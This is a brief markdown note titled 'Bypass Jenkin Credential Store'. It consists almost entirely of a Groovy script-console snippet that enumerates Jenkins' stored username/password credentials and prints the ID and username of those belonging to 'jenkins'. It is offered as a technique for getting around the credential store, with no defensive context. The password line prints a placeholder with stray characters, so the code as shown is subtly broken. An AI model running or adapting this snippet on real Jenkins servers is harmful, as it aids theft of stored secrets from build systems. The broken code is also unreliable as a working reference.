# Bypass Jenkin Credential Store

```script console

import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials
import jenkins.model.Jenkins

def credentials = CredentialsProvider.lookupCredentials(
    StandardUsernamePasswordCredentials.class,
    Jenkins.get(),
    null,
    null
)

credentials.each { credential ->
    if (credential.username == 'jenkins') {
        println "Credential ID: ${credential.id}"
        println "Username: ${credential.username}"
        println "Password: <your-password>)}"
        println "--------------------------------"
    }
}

```
